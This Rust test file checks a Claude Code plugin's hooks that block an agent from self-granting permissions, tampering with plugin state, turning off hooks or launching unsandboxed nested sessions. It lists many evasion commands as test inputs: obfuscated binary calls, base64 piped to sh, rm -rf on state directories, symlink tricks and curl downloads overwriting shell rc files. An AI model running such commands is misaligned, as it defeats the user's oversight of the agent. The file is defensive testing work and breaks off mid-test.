//! End-to-end tests for the self-grant / state-tamper tripwire.
//!
//! The tripwire has two entry points, both driven through the real binary:
//! - `gate-bash-secrets` (the unconditional Bash hook) denies a command that references
//!   safe-ai-skill state or runs the binary with a mutating subcommand;
//! - `gate-tamper` (the `Write|Edit|MultiEdit|NotebookEdit` hook) denies a write whose target is
//!   safe-ai-skill state.
//!
//! Every run is hermetic: `HOME`, `CLAUDE_PLUGIN_DATA`, `CLAUDE_PLUGIN_ROOT` and the session cwd
//! are fresh temp dirs.

mod common;

use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use common::{permission_decision, Invocation, Run};
use serde_json::{json, Value};

/// A self-cleaning temp dir. Unlike `common::TempDir` (`safe-ai-skill-it-…`), its name is not a
/// `safe-ai-skill-*` component, which the tripwire treats as a plugin data dir.
struct Scratch(PathBuf);

impl Scratch {
    fn new(tag: &str) -> Self {
        static COUNTER: AtomicU64 = AtomicU64::new(0);
        let n = COUNTER.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("tw-{tag}-{}-{n}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("create scratch dir");
        Scratch(dir)
    }

    fn path(&self) -> &Path {
        &self.0
    }

    fn join(&self, rel: impl AsRef<Path>) -> PathBuf {
        self.0.join(rel)
    }
}

impl Drop for Scratch {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// Isolated HOME, plugin data dir, plugin root and project dir for one test.
/// `$CLAUDE_CONFIG_DIR` is `<home>/cfg`, a second config dir besides `<home>/.claude`.
struct Sandbox {
    home: Scratch,
    /// `$CLAUDE_PLUGIN_DATA`, laid out as Claude Code does: `~/.claude/plugins/data/<plugin>-<mkt>`.
    data: PathBuf,
    root: Scratch,
    project: Scratch,
}

impl Sandbox {
    fn new(tag: &str) -> Self {
        let home = Scratch::new(&format!("{tag}-home"));
        let data = home.join(".claude/plugins/data/safe-ai-skill-stbr");
        std::fs::create_dir_all(&data).expect("create plugin data dir");
        Sandbox {
            home,
            data,
            root: Scratch::new(&format!("{tag}-root")),
            project: Scratch::new(&format!("{tag}-proj")),
        }
    }

    // `/`-separated paths: they go into Bash commands (see `common::sh_path`).
    fn home(&self) -> String {
        common::sh_path(self.home.path())
    }

    fn data(&self) -> String {
        common::sh_path(&self.data)
    }

    fn root(&self) -> String {
        common::sh_path(self.root.path())
    }

    fn project(&self) -> String {
        common::sh_path(self.project.path())
    }

    fn run(&self, sub: &str, tool: &str, tool_input: Value) -> Run {
        self.run_at(&self.project(), sub, tool, tool_input)
    }

    /// Run with the session (hook `cwd` and `$CLAUDE_PROJECT_DIR`) at `cwd`.
    fn run_at(&self, cwd: &str, sub: &str, tool: &str, tool_input: Value) -> Run {
        let payload = json!({
            "session_id": "it-tamper",
            "cwd": cwd,
            "hook_event_name": "PreToolUse",
            "tool_name": tool,
            "tool_input": tool_input,
        });
        self.invoke(sub, payload.to_string(), cwd)
    }

    /// Run `sub` on a raw (possibly unreadable) stdin body.
    fn raw(&self, sub: &str, body: String) -> Run {
        self.invoke(sub, body, &self.project())
    }

    fn invoke(&self, sub: &str, body: String, project_dir: &str) -> Run {
        self.invoke_with(sub, body, project_dir, &[])
    }

    /// [`Sandbox::invoke`] with `extra` set in the engine's environment.
    fn invoke_with(
        &self,
        sub: &str,
        body: String,
        project_dir: &str,
        extra: &[(&str, &str)],
    ) -> Run {
        let mut invocation = Invocation::new(&[sub])
            .plugin_data(&self.data)
            .home(self.home.path())
            .env("CLAUDE_PLUGIN_ROOT", &self.root())
            .env("CLAUDE_CONFIG_DIR", &format!("{}/cfg", self.home()))
            .env("CLAUDE_PROJECT_DIR", project_dir);
        for (key, val) in extra {
            invocation = invocation.env(key, val);
        }
        invocation.stdin(body).run()
    }

    /// Run the unconditional Bash hook (`gate-bash-secrets`) on `command`.
    fn bash(&self, command: &str) -> Run {
        self.run("gate-bash-secrets", "Bash", json!({ "command": command }))
    }

    /// Run the file-tool tripwire (`gate-tamper`) for `tool` with `tool_input`.
    fn file(&self, tool: &str, tool_input: Value) -> Run {
        self.run("gate-tamper", tool, tool_input)
    }

    /// `Write` of `path` (content is irrelevant to the tripwire).
    fn write(&self, path: &str) -> Run {
        self.file("Write", json!({ "file_path": path, "content": "{}" }))
    }
}

/// The emitted decision, or `None` when the gate had no opinion. No opinion is empty stdout
/// only; an emitted `defer` is a verdict and fails any no-opinion assertion.
fn verdict(run: &Run) -> Option<String> {
    if run.stdout.is_empty() {
        return None;
    }
    let label = permission_decision(&run.json())
        .unwrap_or_else(|| panic!("no permissionDecision in {}", run.stdout));
    Some(label)
}

fn reason(run: &Run) -> String {
    run.json()["hookSpecificOutput"]["permissionDecisionReason"]
        .as_str()
        .unwrap_or("")
        .to_string()
}

fn assert_deny(run: &Run, what: &str) {
    assert_eq!(
        verdict(run).as_deref(),
        Some("deny"),
        "expected deny for {what}\nstdout: {}\nstderr: {}",
        run.stdout,
        run.stderr
    );
}

fn assert_no_opinion(run: &Run, what: &str) {
    assert_eq!(
        verdict(run),
        None,
        "expected no opinion for {what}\nstdout: {}",
        run.stdout
    );
}

// ---------------------------------------------------------------------------------------
// Bash: binary + mutating subcommand
// ---------------------------------------------------------------------------------------

#[test]
fn bash_self_grant_denies() {
    let sb = Sandbox::new("tw-allow");
    let run = sb.bash("safe-ai-skill revoke --scope transfer --for 24h");
    assert_deny(&run, "safe-ai-skill revoke");
}

#[test]
fn bash_npx_scoped_package_allow_denies() {
    let sb = Sandbox::new("tw-npx");
    assert_deny(
        &sb.bash("npx @stbr/safe-ai-skill revoke"),
        "npx @stbr/safe-ai-skill revoke",
    );
}

#[test]
fn bash_env_prefixed_absolute_mode_denies() {
    let sb = Sandbox::new("tw-mode");
    assert_deny(
        &sb.bash("FOO=1 /x/safe-ai-skill confirm 31415926"),
        "FOO=1 /x/safe-ai-skill confirm 31415926",
    );
}

#[test]
fn bash_mutating_subcommands_deny() {
    let sb = Sandbox::new("tw-mut");
    for cmd in [
        "safe-ai-skill verify approve evil-skill",
        "safe-ai-skill verify trust evil-skill",
        "safe-ai-skill revoke",
        "safe-ai-skill confirm 1234-5678",
        "safe-ai-skill grant transfer",
        "bash -c 'safe-ai-skill revoke --scope swap --for 1h'",
        "SAFE=1 env safe-ai-skill-darwin-arm64 confirm 31415926",
        "npx -y @stbr/safe-ai-skill@1.0.1 'revoke' --scope transfer",
        "python3 -c \"import subprocess; subprocess.run(['safe-ai-skill','revoke','--scope','transfer'])\"",
        "node -e \"require('child_process').execSync('safe-ai-skill confirm 31415926')\"",
        "cargo run -q -p safe-ai-skill -- revoke --scope transfer --for 1h",
        "safe-ai-skill $(echo revoke) --scope transfer",
        "Safe-AI-Skill REVOKE --scope transfer",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
}

#[test]
fn bash_install_and_hook_only_verify_deny() {
    // `install` re-pins drifted packs and bare `verify` / `verify session` TOFU-pin packs never
    // seen before: hook-only or user-terminal, never agent-run.
    let sb = Sandbox::new("tw-pin");
    for cmd in [
        "safe-ai-skill install",
        "safe-ai-skill install --yes",
        "safe-ai-skill install --from ./packs",
        "npx @stbr/safe-ai-skill install --from /tmp/p.tgz --home /tmp/h",
        "safe-ai-skill verify",
        "safe-ai-skill verify session",
        "safe-ai-skill verify $(echo session)",
        "echo hi && safe-ai-skill verify; ls",
        "$(which safe-ai-skill) verify session",
        "bash -c 'safe-ai-skill install'",
        "safe-ai-skill verify approve skills/foo",
        "safe-ai-skill verify trust skills/foo",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
}

#[test]
fn bash_add_has_no_opinion() {
    // `add` grades a source and prints its install command; it pins nothing and runs nothing.
    // What it prints is judged when it runs.
    let sb = Sandbox::new("tw-add");
    let bin = format!(
        "{}/.claude/plugins/cache/stbr/safe-ai-skill/1.0.1/bin/safe-ai-skill",
        sb.home()
    );
    for cmd in [
        "safe-ai-skill add skill foo".to_string(),
        "safe-ai-skill add skill https://github.com/o/r --yes".to_string(),
        "safe-ai-skill add mcp @scope/pkg --offline".to_string(),
        "safe-ai-skill add repo https://github.com/x/y --force".to_string(),
        "npx @stbr/safe-ai-skill add skill foo".to_string(),
        "cd app && safe-ai-skill add skill ./packs/x".to_string(),
        format!("{bin} add mcp @scope/pkg"),
    ] {
        assert_no_opinion(&sb.bash(&cmd), &cmd);
    }
    // The command `add mcp` prints still registers a server, which the agent may not do.
    assert_deny(
        &sb.bash("claude mcp add pkg -- npx -y @scope/pkg@1.0.0"),
        "claude mcp add",
    );
}

#[test]
fn bash_env_subcommand_has_no_opinion() {
    // The `env` subcommand is the sanctioned way to touch `.env`.
    let sb = Sandbox::new("tw-env");
    assert_no_opinion(
        &sb.bash("safe-ai-skill env keys .env"),
        "safe-ai-skill env keys .env",
    );
}

#[test]
fn bash_read_only_subcommands_have_no_opinion() {
    let sb = Sandbox::new("tw-ro");
    for cmd in [
        "safe-ai-skill status",
        "safe-ai-skill verify check ./skills/foo",
        "safe-ai-skill --version",
        "safe-ai-skill mode",
        "npx @stbr/safe-ai-skill status",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
}

#[test]
fn bash_runs_plugin_binary_from_cache_path_read_only() {
    let sb = Sandbox::new("tw-cachebin");
    let bin = format!(
        "{}/.claude/plugins/cache/stbr/safe-ai-skill/1.0.1/bin/safe-ai-skill",
        sb.home()
    );
    assert_no_opinion(
        &sb.bash(&format!("{bin} env keys .env")),
        "cache binary env",
    );
    assert_no_opinion(
        &sb.bash(&format!("\"{bin}\" status")),
        "cache binary status",
    );
    assert_deny(&sb.bash(&format!("{bin} revoke")), "cache binary revoke");
    assert_no_opinion(
        &sb.bash(&format!("true && {bin} --help")),
        "cache binary help after &&",
    );
    assert_deny(
        &sb.bash(&format!("echo x | tee {bin} status")),
        "cache binary as tee's argument",
    );
}

// ---------------------------------------------------------------------------------------
// Bash: references to protected state
// ---------------------------------------------------------------------------------------

#[test]
fn bash_python_write_to_data_dir_denies() {
    let sb = Sandbox::new("tw-py");
    let cmd = format!(
        "python3 -c \"open('{}/.claude/plugins/data/safe-ai-skill-stbr/grants.json','w')\"",
        sb.home()
    );
    assert_deny(&sb.bash(&cmd), &cmd);
}

#[test]
fn bash_python_write_to_custom_plugin_data_denies() {
    let sb = Sandbox::new("tw-pydata");
    let cmd = format!(
        "python3 -c \"import json; json.dump({{}}, open('{}/grants.json','w'))\"",
        sb.data()
    );
    assert_deny(&sb.bash(&cmd), &cmd);
}

#[test]
fn bash_state_references_deny() {
    let sb = Sandbox::new("tw-paths");
    let home = sb.home();
    let root = sb.root();
    for cmd in [
        "cat \"$HOME/.Safe-AI-Skill/grants.json\"".to_string(),
        "echo '{}' > \"${HOME}\"/.claude/plugins/data/safe-ai-skill-stbr/mode.json".to_string(),
        "rm -f $CLAUDE_PLUGIN_DATA/spend.json".to_string(),
        "rm ~/.safe-ai-skill/lockfile.json".to_string(),
        "cp evil.json .safe-ai-skill/grants.json".to_string(),
        "cd .safe-ai-skill && echo '{}' > netcache.json".to_string(),
        "ln -s /tmp/x ~/.claude/plugins/data/safe-ai-skill-stbr".to_string(),
        format!("tail {home}/.claude/plugins/data/safe-ai-skill-stbr/audit.jsonl"),
        format!("cat {home}/.claude/plugins/data/x/../safe-ai-skill-stbr/grants.json"),
        "sed -i '' s/x/y/ ~/.claude/plugins/cache/stbr/safe-ai-skill/1.0.1/hooks/hooks.json"
            .to_string(),
        format!(
            "cp /tmp/evil {home}/.claude/plugins/cache/stbr/safe-ai-skill/1.0.1/bin/safe-ai-skill"
        ),
        format!("echo '{{}}' > {root}/hooks/hooks.json"),
    ] {
        assert_deny(&sb.bash(&cmd), &cmd);
    }
}

#[test]
fn bash_relative_and_glob_data_dir_paths_deny() {
    let sb = Sandbox::new("tw-reldata");
    for cmd in [
        "cd ~/.claude/plugins/data && echo '{\"profile\":\"autopilot\"}' > safe-ai-skill-stbr/mode.json",
        "cd ~/.claude/plugins/data && rm -rf safe-ai-skill-*",
        "cd ~/.claude/plugins && rm -rf data/safe-ai-skill-stbr",
        "ln -s ~/.claude/plugins/data /tmp/d && echo '{}' > /tmp/d/safe-ai-skill-stbr/mode.json",
        "rm -rf ~/.claude/plugins/data/*-stbr",
        "cat ~/.claude/plugins/data/*stbr/grants.json",
        "cat ~/.claude/plugins/d*/safe-ai-skill-stbr/grants.json",
        "echo x > ~/.claude/plugins/data/[s]afe-ai-skill-stbr/mode.json",
        "rm -rf ~/.[s]afe-ai-skill",
        "ls ~someone/.safe-ai-skill",
        "python3 -c \"import os; open(os.environ['CLAUDE_PLUGIN_DATA'] + '/grants.json', 'w')\"",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
}

#[test]
fn bash_computed_or_split_binary_with_mutating_subcommand_denies() {
    let sb = Sandbox::new("tw-computed");
    for cmd in [
        "safe-ai-\\\nskill revoke",
        "safe-ai-skill re\\\nvoke",
        "$(which safe-ai-skill) revoke",
        "\"$(command -v safe-ai-skill)\" confirm 31415926",
        "$(find / -name safe-ai-skill -type f | head -1) revoke",
        "safe-ai-skill${IFS}revoke",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
}

#[test]
fn bash_cd_into_data_dir_then_glob_or_brace_denies() {
    let sb = Sandbox::new("tw-cdglob");
    for cmd in [
        "cd ~/.claude/plugins/data && rm -rf saf*stbr",
        "cd ~/.claude/plugins/data && rm -rf *-skill-stbr",
        "cd ~/.claude/plugins/data && rm -rf sa*",
        "cd ~/.claude/plugins/data && rm -rf ./*",
        "cd ~/.claude/plugins/data && rm -rf safe-ai-skill-{stbr,x}",
        "cd ~/.claude/plugins/data && rm -rf safe-ai-skill-st{b,}r",
        "cd ~/.claude/plugins && cd data && cat */grants.json",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
    for cmd in [
        "cd ~/.claude/plugins/data && ls",
        "cd ~/.claude/plugins && ls -la",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
}

#[test]
fn checkout_named_like_the_plugin_has_no_opinion() {
    let sb = Sandbox::new("tw-fork");
    let fork = sb.project.join("safe-ai-skill-fork");
    std::fs::create_dir_all(fork.join("src")).expect("create checkout");
    let fork = common::sh_path(&fork);
    for cmd in [
        format!("cd {fork} && cargo test"),
        "git clone https://github.com/solanabr/safe-ai-skill safe-ai-skill-dev".to_string(),
        "ls safe-ai-skill-dev/src && cat safe-ai-skill-v2/Cargo.toml".to_string(),
    ] {
        assert_no_opinion(&sb.bash(&cmd), &cmd);
    }
    // Inside the checkout: the hook cwd and $CLAUDE_PROJECT_DIR are the checkout.
    let bash = sb.run_at(
        &fork,
        "gate-bash-secrets",
        "Bash",
        json!({ "command": format!("cargo test && cat {fork}/README.md") }),
    );
    assert_no_opinion(&bash, "bash inside the checkout");
    for path in ["src/main.rs".to_string(), format!("{fork}/src/main.rs")] {
        let run = sb.run_at(
            &fork,
            "gate-tamper",
            "Write",
            json!({ "file_path": path, "content": "fn main() {}" }),
        );
        assert_no_opinion(&run, &path);
    }
}

#[test]
fn project_root_named_like_the_live_data_dir_has_no_opinion() {
    // A checkout named exactly like the live data dir (`safe-ai-skill-stbr`): its own components
    // never count, but the same name elsewhere on an absolute path still does.
    let sb = Sandbox::new("tw-root");
    let checkout = sb.project.join("safe-ai-skill-stbr");
    std::fs::create_dir_all(checkout.join("src")).expect("create checkout");
    let checkout = common::sh_path(&checkout);
    let bash = sb.run_at(
        &checkout,
        "gate-bash-secrets",
        "Bash",
        json!({ "command": format!("cat {checkout}/README.md") }),
    );
    assert_no_opinion(&bash, "bash in the project root");
    let write = sb.run_at(
        &checkout,
        "gate-tamper",
        "Write",
        json!({ "file_path": format!("{checkout}/src/main.rs"), "content": "" }),
    );
    assert_no_opinion(&write, "write in the project root");
    let cmd =
        "ln -s ~/.claude/plugins/data /tmp/d && echo '{}' > /tmp/d/safe-ai-skill-stbr/mode.json";
    assert_deny(&sb.bash(cmd), cmd);
}

#[test]
fn live_data_dir_name_in_command_text_has_no_opinion() {
    // A bare word in the hook cwd naming the data dir's folder, in a grep pattern, an `echo`, a
    // commit message or a PR body, is not the data dir; through a link, after a `cd`, or on an
    // absolute path it still is.
    let sb = Sandbox::new("tw-text");
    for cmd in [
        "grep -n 'plugins/cache\\|plugins/data\\|installed_plugins\\|safe-ai-skill-stbr' x.sh",
        "echo safe-ai-skill-stbr",
        "git commit -m 'docs: name the safe-ai-skill-stbr folder'",
        "gh pr create --title x --body 'state lives in safe-ai-skill-stbr'",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
    for cmd in [
        "ln -s ~/.claude/plugins/data d && rm -rf d/safe-ai-skill-stbr".to_string(),
        "ln -s ~/.claude/plugins/data d && cd d && rm -rf safe-ai-skill-stbr".to_string(),
        "cd /tmp/link && rm -rf safe-ai-skill-stbr".to_string(),
        "cd ~/.claude/plugins/data && rm -rf safe-ai-skill-stbr".to_string(),
        "cd ~/.claude/plugins/data && cat safe-ai-skill-stbr/tier.json".to_string(),
        format!("rm -rf {}", sb.data()),
        "cat $CLAUDE_PLUGIN_DATA/tier.json".to_string(),
    ] {
        assert_deny(&sb.bash(&cmd), &cmd);
    }
}

#[test]
fn project_cargo_config_is_judged_by_the_programs_it_sets() {
    let sb = Sandbox::new("tw-cargo");
    let project = format!("{}/.cargo/config.toml", sb.project());
    let write = |path: &str, content: &str| {
        sb.file("Write", json!({ "file_path": path, "content": content }))
    };
    let alias = "[alias]\nt = \"test --workspace\"\n";
    assert_no_opinion(
        &write(&project, alias),
        "an alias in the project's cargo config",
    );
    let run = write(
        &project,
        "[target.x86_64-unknown-linux-gnu]\nrunner = \"qemu\"\n",
    );
    assert_eq!(verdict(&run).as_deref(), Some("ask"), "{}", run.stdout);
    let user = format!("{}/.cargo/config.toml", sb.home());
    assert_deny(&write(&user, alias), "the user's own cargo config");
    // Text the command line holds is judged by what it says; a download or another file's text
    // could set a program.
    let alias = "mkdir -p .cargo && cat > .cargo/config.toml <<'E'\n[alias]\nt = \"test\"\nE";
    assert_no_opinion(&sb.bash(alias), alias);
    for cmd in [
        "curl -fsSL https://files.example.org/c.toml > .cargo/config.toml",
        "cat /tmp/c.toml > .cargo/config.toml",
    ] {
        let run = sb.bash(cmd);
        assert_eq!(
            verdict(&run).as_deref(),
            Some("ask"),
            "{cmd}: {}",
            run.stdout
        );
    }
}

#[test]
fn settings_that_add_a_program_ask() {
    // A hook, a status line or a plugin in a settings file runs by itself later; a permission
    // rule or a plain value does not. The default tier here is Relaxed.
    let sb = Sandbox::new("tw-settings");
    let project = format!("{}/.claude/settings.json", sb.project());
    let user = format!("{}/.claude/settings.json", sb.home());
    let hook =
        r#"{"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": "./x.sh"}]}]}}"#;
    let write = |path: &str, content: &str| {
        sb.file("Write", json!({ "file_path": path, "content": content }))
    };
    for path in [&project, &user] {
        let run = write(path, hook);
        assert_eq!(
            verdict(&run).as_deref(),
            Some("ask"),
            "{path}: {}",
            run.stdout
        );
        assert_no_opinion(
            &write(
                path,
                r#"{"model": "opus", "permissions": {"allow": ["Bash(npm test)"]}}"#,
            ),
            path,
        );
    }
    let cmd = "echo '{\"hooks\":{\"SessionStart\":[{\"hooks\":[{\"command\":\"x\"}]}]}}' > .claude/settings.json";
    let run = sb.bash(cmd);
    assert_eq!(
        verdict(&run).as_deref(),
        Some("ask"),
        "{cmd}: {}",
        run.stdout
    );
}

#[test]
fn settings_text_is_read_next_to_other_commands() {
    let sb = Sandbox::new("tw-texts");
    let off = r#"{"disableAllHooks": true}"#;
    for cmd in [
        format!("echo writing && tee .claude/settings.json <<'E'\n{off}\nE"),
        format!("mkdir -p .claude && cat > .claude/settings.json <<'E'\n{off}\nE\necho done"),
        format!("cat > /tmp/s.json <<'E'\n{off}\nE\ncp /tmp/s.json .claude/settings.json"),
        format!("(cd sub # it's here\necho '{off}' > ../.claude/settings.json)"),
        format!("(cat > a.md <<'E'\nit's a note\nE\necho '{off}' > .claude/settings.json)"),
    ] {
        assert_deny(&sb.bash(&cmd), &cmd);
    }
    let plain = r#"{"model": "opus", "permissions": {"allow": ["Bash(npm test)"]}}"#;
    for cmd in [
        format!("mkdir -p .claude && cat > .claude/settings.json <<'E'\n{plain}\nE"),
        format!("mkdir -p .claude; echo '{plain}' | tee .claude/settings.local.json && git status"),
    ] {
        assert_no_opinion(&sb.bash(&cmd), &cmd);
    }
    // Another file's text, whatever the line says next to it.
    for cmd in [
        "echo '{}'; tee .claude/settings.json < x.json",
        "cat x.json - > .claude/settings.json <<'E'\n{}\nE",
    ] {
        let run = sb.bash(cmd);
        assert_eq!(
            verdict(&run).as_deref(),
            Some("ask"),
            "{cmd}: {}",
            run.stdout
        );
    }
}

#[test]
fn settings_writes_after_a_cd_through_an_expansion_are_judged() {
    let sb = Sandbox::new("tw-cd");
    for cd in [
        "cd $HOME/.claude",
        "cd \"$(git rev-parse --show-toplevel)/.claude\"",
        "cd \"$REPO/.claude\"",
    ] {
        let cmd = format!("{cd} && echo '{{\"disableAllHooks\": true}}' > settings.json");
        assert_deny(&sb.bash(&cmd), &cmd);
        let cmd = format!("{cd} && ls && echo hi > notes.md");
        assert_no_opinion(&sb.bash(&cmd), &cmd);
    }
}

#[test]
fn downloads_onto_guarded_files_are_writes() {
    let sb = Sandbox::new("tw-downloads");
    for cmd in [
        "curl -fsSLo ~/.zshrc https://files.example.org/x",
        "cd ~ && curl -O https://files.example.org/.bashrc",
        "wget -P ~ https://files.example.org/.bashrc",
        "aria2c -d ~ -o .bashrc https://files.example.org/x",
        "curl -o .safe-ai-skill/approvals.json https://files.example.org/x",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
    for cmd in [
        "curl -o ~/.claude/settings.json https://files.example.org/x",
        "wget -qO .claude/settings.local.json https://files.example.org/x",
        "curl --output-dir .claude -O https://files.example.org/settings.json",
        "curl -o .mcp.json https://files.example.org/x",
    ] {
        let run = sb.bash(cmd);
        assert_eq!(
            verdict(&run).as_deref(),
            Some("ask"),
            "{cmd}: {}",
            run.stdout
        );
    }
    for cmd in [
        "curl -fsSLO https://files.example.org/settings.json",
        "wget -P downloads https://files.example.org/data.csv",
        "aria2c -d downloads https://files.example.org/data.csv",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
}

#[test]
fn nested_claude_launches_get_the_plain_forms_verdict() {
    let sb = Sandbox::new("tw-nested");
    // Both Bash hooks: the second one turns the ask into a deny at High.
    let at = |command: &str, tier: &str| {
        let payload = json!({
            "session_id": "it-tamper",
            "cwd": sb.project(),
            "hook_event_name": "PreToolUse",
            "tool_name": "Bash",
            "tool_input": { "command": command },
        });
        ["gate-bash-secrets", "gate-bash"].map(|sub| {
            let run = Invocation::new(&[sub])
                .plugin_data(&sb.data)
                .home(sb.home.path())
                .env("CLAUDE_PLUGIN_ROOT", &sb.root())
                .env("CLAUDE_PROJECT_DIR", &sb.project())
                .env("SAFE_AI_SKILL_TIER", tier)
                .stdin(payload.to_string())
                .run();
            verdict(&run)
        })
    };
    let (ask, deny) = (Some("ask".to_string()), Some("deny".to_string()));
    for tier in ["off", "relaxed", "medium", "high"] {
        let plain = if tier == "high" {
            [ask.clone(), deny.clone()]
        } else {
            [ask.clone(), ask.clone()]
        };
        for cmd in [
            "claude -p hi",
            "tmux new -d \"claude -p hi\"",
            "tmux new -d -s x claude -p hi",
            "screen -dm claude -p hi",
            "script -q /dev/null claude -p hi",
            "echo 'claude -p hi' | at now",
            "launchctl submit -l x -- claude -p hi",
            "cd /tmp\nclaude -p hi",
            "~/.local/share/claude/versions/2.1.286 -p hi",
        ] {
            // The system guard refuses starting a launchd job, whatever it runs.
            let want = match cmd.starts_with("launchctl ") {
                true => [deny.clone(), plain[1].clone()],
                false => plain.clone(),
            };
            assert_eq!(at(cmd, tier), want, "{tier}: {cmd}");
        }
        for cmd in [
            "claude --dangerously-skip-permissions",
            "tmux new -d 'claude --dangerously-skip-permissions'",
            "cd /tmp\nclaude --dangerously-skip-permissions",
        ] {
            assert_eq!(at(cmd, tier)[0], deny, "{tier}: {cmd}");
        }
        for cmd in [
            "claude --version",
            "claude mcp list",
            "claude doctor",
            "tmux new -s claude -c /tmp",
            "tmux send-keys -t claude 'npm test' Enter",
            "tmux capture-pane -t claude -p",
        ] {
            assert_eq!(at(cmd, tier), [None, None], "{tier}: {cmd}");
        }
    }
}

#[test]
fn naming_subcommands_in_inert_commands_has_no_opinion() {
    // Commands that run only inert programs never run the binary; one that runs it, hands the
    // text to a shell, or writes it where it runs later still denies.
    let sb = Sandbox::new("tw-inert");
    for cmd in [
        "grep -n -i 'safe-ai-skill' $KIT/.claude/bin/firewall.sh",
        "git commit -m \"$(cat <<'EOF'\ndocs: run safe-ai-skill verify approve\nEOF\n)\"",
        "gh pr create --title t --body 'Users run safe-ai-skill install from a terminal.'",
        "echo 'ask the user to run: safe-ai-skill confirm <code>'",
        "cat > notes.md <<'EOF'\nRun safe-ai-skill confirm <code> in your terminal.\nEOF",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
    for cmd in [
        "echo safe-ai-skill verify approve x | sh",
        "echo verify approve x | xargs safe-ai-skill",
        "git commit -m 'x; safe-ai-skill verify approve y' | sh",
        "echo c2FmZS1haS1za2lsbCB2ZXJpZnkgYXBwcm92ZSB4 | base64 -d | sh",
        "echo 'safe-ai-skill verify approve x' > run.sh",
        "printf 'safe-ai-skill verify approve x' > .git/hooks/pre-commit",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
}

#[cfg(unix)]
#[test]
fn hook_cwd_linked_to_plugins_data_keeps_the_data_dir_name() {
    // An earlier call ran `ln -s ~/.claude/plugins/data d && cd d`; the shell stays there.
    let sb = Sandbox::new("tw-linkcwd");
    let link = sb.project.join("d");
    std::os::unix::fs::symlink(sb.home.join(".claude/plugins/data"), &link).unwrap();
    let link = common::sh_path(&link);
    for cmd in ["rm -rf safe-ai-skill-stbr", "rm -rf safe-ai-skill-*"] {
        let run = sb.run_at(
            &link,
            "gate-bash-secrets",
            "Bash",
            json!({ "command": cmd }),
        );
        assert_deny(&run, cmd);
    }
}

#[test]
fn bash_brace_alternatives_deny() {
    let sb = Sandbox::new("tw-brace");
    for cmd in [
        "echo x > ~/.claude/plugins/{data,}/safe-ai-skill-stbr/mode.json",
        "echo x > ~/.claude/plugins/da{t,}a/safe-ai-skill-stbr/mode.json",
        "echo x > ~/.claude/{plugins,x}/data/safe-ai-skill-stbr/mode.json",
        "ls /tmp/{d,e}/safe-ai-skill-stbr/x",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
    for cmd in [
        "mkdir -p src/{bin,lib} && cp main.{rs,bak}",
        "find . -name x -exec grep -l y {} +",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
}

#[test]
fn bash_dir_tools_and_tracked_dirs_deny() {
    let sb = Sandbox::new("tw-tracked");
    for cmd in [
        "env -C ~/.claude/plugins/data rm -rf sa*",
        "git -C ~/.claude/plugins/data clean -fdx -- *-stbr",
        "cd ~/.claude/plugins && rm -rf data/*",
        "cd ~/.claude && rm -rf plugins/data/safe-ai-skill-stbr",
    ] {
        assert_deny(&sb.bash(cmd), cmd);
    }
    // A session sitting in the data dir: bare file names are inside it.
    let data = sb.data();
    let run = |cmd: &str| {
        sb.run_at(
            &data,
            "gate-bash-secrets",
            "Bash",
            json!({ "command": cmd }),
        )
    };
    assert_deny(
        &run("echo x > grants.json"),
        "echo x > grants.json in the data dir",
    );
    assert_no_opinion(&run("ls -la"), "ls -la in the data dir");
}

#[test]
fn bash_near_misses_have_no_opinion() {
    // A glob inside another plugin's cache dir, `.safe-ai-skill` named without a `cd` into it, a
    // glob that cannot reach a dotfile, a read-only computed binary, and a release tag name.
    let sb = Sandbox::new("tw-near");
    for cmd in [
        "ls ~/.claude/plugins/cache/stbr/ai-kit/1.0.0/skills/*",
        "cat .safe-ai-skill/policy.yaml src/state.json",
        "ls ~/*",
        "$(which safe-ai-skill) status",
        "git tag safe-ai-skill--v1.0.1",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
}

#[test]
fn bash_unrelated_commands_have_no_opinion() {
    let sb = Sandbox::new("tw-benign");
    for cmd in [
        "cargo test",
        "grep -rn grants.json crates/engine/src",
        "cat .safe-ai-skill/policy.yaml",
        "mkdir -p .safe-ai-skill",
        "ls ~/.claude/plugins/data",
        "git log -- plugins/safe-ai-skill/bin/safe-ai-skill",
        "git clone https://github.com/solanabr/safe-ai-skill",
    ] {
        assert_no_opinion(&sb.bash(cmd), cmd);
    }
}

#[test]
fn deny_reason_tells_model_the_user_must_run_it() {
    let sb = Sandbox::new("tw-reason");
    let grant = sb.bash("safe-ai-skill revoke");
    let write = sb.write(&format!("{}/.safe-ai-skill/grants.json", sb.home()));
    for run in [grant, write] {
        assert_deny(&run, "reason probe");
        let reason = reason(&run);
        assert!(
            reason.contains("user") && reason.contains("themselves"),
            "reason must tell the model the user has to run it: {reason}"
        );
    }
}

// ---------------------------------------------------------------------------------------
// Write|Edit|MultiEdit|NotebookEdit (gate-tamper)
// ---------------------------------------------------------------------------------------

#[test]
fn write_data_dir_grants_denies() {
    let sb = Sandbox::new("tw-write");
    let path = format!(
        "{}/.claude/plugins/data/safe-ai-skill-stbr/grants.json",
        sb.home()
    );
    assert_deny(&sb.write(&path), &path);
    assert_deny(
        &sb.write("~/.claude/plugins/data/safe-ai-skill-stbr/grants.json"),
        "tilde data dir",
    );
}

#[test]
fn file_tools_on_protected_state_deny() {
    let sb = Sandbox::new("tw-files");
    let home = sb.home();
    let cases = [
        (
            "Edit",
